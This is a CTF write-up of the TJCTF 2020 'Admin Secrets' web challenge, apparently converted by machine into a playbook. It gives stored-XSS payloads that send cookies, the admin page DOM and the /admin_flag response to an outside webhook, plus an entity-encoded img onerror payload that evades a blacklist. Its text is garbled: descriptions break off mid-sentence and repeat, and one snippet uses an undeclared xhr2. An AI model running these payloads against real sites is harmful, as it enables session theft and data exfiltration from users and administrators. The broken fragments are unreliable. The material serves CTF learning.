# Admin Secrets

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B9CC432BAC6AD168`
> Repository: apoirrier/CTFs-writeups
> Original path: TJCTF2020/Web/AdminSecrets.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Web/AdminSecrets.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** TJCTF 2020
**Difficulty:** 

## Description

We are given a website. We connect to it, create an account, and then we can post messages. Once the message is posted, we can see it on a list, and report it to the admin. As the description suggests, we want to steal the flag from the admin. This looks a lot like a reflected XSS), so let's try that.

## Concept

Reproduce the documented solution for Admin Secrets and recover the flag.

## Objective

Reproduce the documented solution for Admin Secrets and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed.

## Indicators

- Test code injection
- Test XSS
- Leak relevant data
- Looking at the admin console

## Phases

### exploitation: Test code injection

First step is to verify that we can inject code in the posts. To this end, we simply enter: Then post it. When we go to the page where the post is displayed, we do get an alert. So we can inject javascript!

Documented artifact:
alert("Hello there")

### analysis: Test XSS

Then we want to check that the admin does execute the code we send to him. To do this, we'll inject a simple code which will send a message to a server we control. First let's set up an HTTP server. I've used https://webhook.site to create a webhook where I can send data. Next I create the payload: This will simply send a message to my webhook. I test it, and I receive a first message when I read my own post, and when I send it to the admin I get the second message. So the admin reads what I'm s

Documented artifact:

var xhr = new XMLHttpRequest();
xhr.open("POST", "https://webhook.site/5d002a10-23f5-4946-a997-3cac4c81d807", true);
xhr.send(JSON.stringify({
    "a": "Hello there"
}));

### analysis: Leak relevant data

Then I want to leak relevant data. As I said earlier, I would like to leak his cookie to impersonate him. So let's try it: However, I don't get the cookies (neither from me nor from the admin). After looking it up, it seems that this is because they are HTTPOnly cookies, therefore scripts cannot access them. On the admin page I receive a hint though (stored as a regular cookie): Check the admin console!.

Documented artifact:

var xhr = new XMLHttpRequest();
xhr.open("POST", "https://webhook.site/5d002a10-23f5-4946-a997-3cac4c81d807", true);
xhr.send(JSON.stringify({
    "a": document.cookie
}));

### analysis: Looking at the admin console

On the main webpage, there is a comment saying that at this place there is an admin console (but of course, as I am not an admin, I cannot see it). Therefore instead of leaking the admin cookies, I will print its page. Let's try it: Sadly I can't see the admin panel... After thinking a lot about it I understood why: the script is executed before the page has finished to be loaded, therefore I only receive an incomplete page! So let's try to wait for the page to be loaded: Yes now I receive the c

Documented artifact:

var xhr = new XMLHttpRequest();
xhr.open("POST", "https://webhook.site/5d002a10-23f5-4946-a997-3cac4c81d807", true);
var text = new XMLSerializer().serializeToString(document);
xhr.send(JSON.stringify({
    "a": text
}));

### analysis: Looking at the admin console (command 2)

On the main webpage, there is a comment saying that at this place there is an admin console (but of course, as I am not an admin, I cannot see it). Therefore instead of leaking the admin cookies, I will print its page. Let's try it: Sadly I can't see the admin panel... After thinking a lot about it I understood why: the script is executed before the page has finished to be loaded, therefore I only receive an incomplete page! So let's try to wait for the page to be loaded: Yes now I receive the c

Documented artifact:

window['onload'] = function() {
    var xhr = new XMLHttpRequest();
    var text = new XMLSerializer().serializeToString(document);
    xhr.open('POST', 'https://webhook.site/5d002a10-23f5-4946-a997-3cac4c81d807', true);

    xhr2.send(JSON.stringify({
        'a': text
    }));
};

### analysis: Looking at the admin console (command 3)

On the main webpage, there is a comment saying that at this place there is an admin console (but of course, as I am not an admin, I cannot see it). Therefore instead of leaking the admin cookies, I will print its page. Let's try it: Sadly I can't see the admin panel... After thinking a lot about it I understood why: the script is executed before the page has finished to be loaded, therefore I only receive an incomplete page! So let's try to wait for the page to be loaded: Yes now I receive the c

Documented artifact:

    
        
                    
        

        
            
                
                    Home(current)
                
            
        
    

    
        
            
                Textbin
            
        

        

            
                
                    window['onload'] = function() {
                        var xhr = new XMLHttpRequest();
                        var text = new XMLSerializer().serializeToString(document);
                        xhr.open('POST', 'https://webhook.site/5d002a10-23f5-4946-a997-3cac4c81d807', true);

### flag_recovery: Getting the flag

The following code from the listing above is of interest: So when the flag button is clicked, a query to /admin_flag is performed, and it is then displayed in the #responseAlert label. To simplify, we know the flag is located at the /admin_flag endpoint. Of course we cannot access it when we are a regular user. But then we may access it when we are admin. So let's send to the admin the following code: It works! Sadly we do not get the flag yet... The anwer we get is: This post contains unsafe co

```javascript
var flag = '';
f = function(e) {
    $.ajax({
        type: "GET",
        url: "/admin_flag",
        success: function(resp) {
            flag = resp;
            $("#responseAlert").text(resp);
            $("#responseAlert").css("display", "");
        }
    }) return flag;
};
$('.flag-button').on('click', f);
```

### flag_recovery: Getting the flag (command 2)

The following code from the listing above is of interest: So when the flag button is clicked, a query to /admin_flag is performed, and it is then displayed in the #responseAlert label. To simplify, we know the flag is located at the /admin_flag endpoint. Of course we cannot access it when we are a regular user. But then we may access it when we are admin. So let's send to the admin the following code: It works! Sadly we do not get the flag yet... The anwer we get is: This post contains unsafe co

Documented artifact:

window['onload'] = function() {
    var xhr = new XMLHttpRequest();
    xhr.open('GET', '/admin_flag', false);
    xhr.send();
    var xhr2 = new XMLHttpRequest();
    xhr2.open('POST', 'https://webhook.site/5d002a10-23f5-4946-a997-3cac4c81d807', true);

    xhr2.send(JSON.stringify({
        'a': xhr.response
    }));
};

### analysis: Obfuscating our payload

So now we have a working payload, but there is a blacklist in place. We need to obfuscate our code so we bypass the blacklist. It is really tight actually: it does not accept single or double quotes, backticks, parenthesis, tags or javascript string. Trying to bypass the filter by changing the case does not work either. Finally I got this payload working: Basically, I replaced the tag by a tag. I used the fact that for source and onerror parameters we can omit the quotes. And I encoded the javas

Documented artifact:
<img src=c onerror=&#000010&#000032&#000032&#000032&#000032&#0000119&#0000105&#0000110&#0000100&#0000111&#0000119&#000091&#000039&#0000111&#0000110&#0000108&#0000111&#000097&#0000100&#000039&#000093&#000032&#000061&#000032&#0000102&#0000117&#0000110&#000099&#0000116&#0000105&#0000111&#0000110&#000040&#000041&#000032&#0000123&#000010&#000032&#000032&#000032&#000032&#000032&#000032&#000032&#000032&#0000118&#000097&#0000114&#000032&#0000120&#0000104&#0000114&#000032&#000061&#000032&#0000110&#0000101&#0000119&#000032&#000088&#000077&#000076&#000072&#0000116&#0000116&#0000112&#000082&#0000101&#0000113&#0000117&#0000101&#0000115&#0000116&#000040&#000041&#000059&#000010&#000032&#000032&#000032&#000032&#000032&#000032&#000032&#000032&#0000120&#0000104&#0000114&#000046&#0000111&#0000112&#0000101&#0000110&#000040&#000039&#000071&#000069&#000084&#000039&#000044&#000032&#000039&#000047&#000097&#0000100&#0000109&#0000105&#0000110&#000095&#0000102&#0000108&#000097&#0000103&#00

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TJCTF2020/Web/AdminSecrets.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Web/AdminSecrets.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
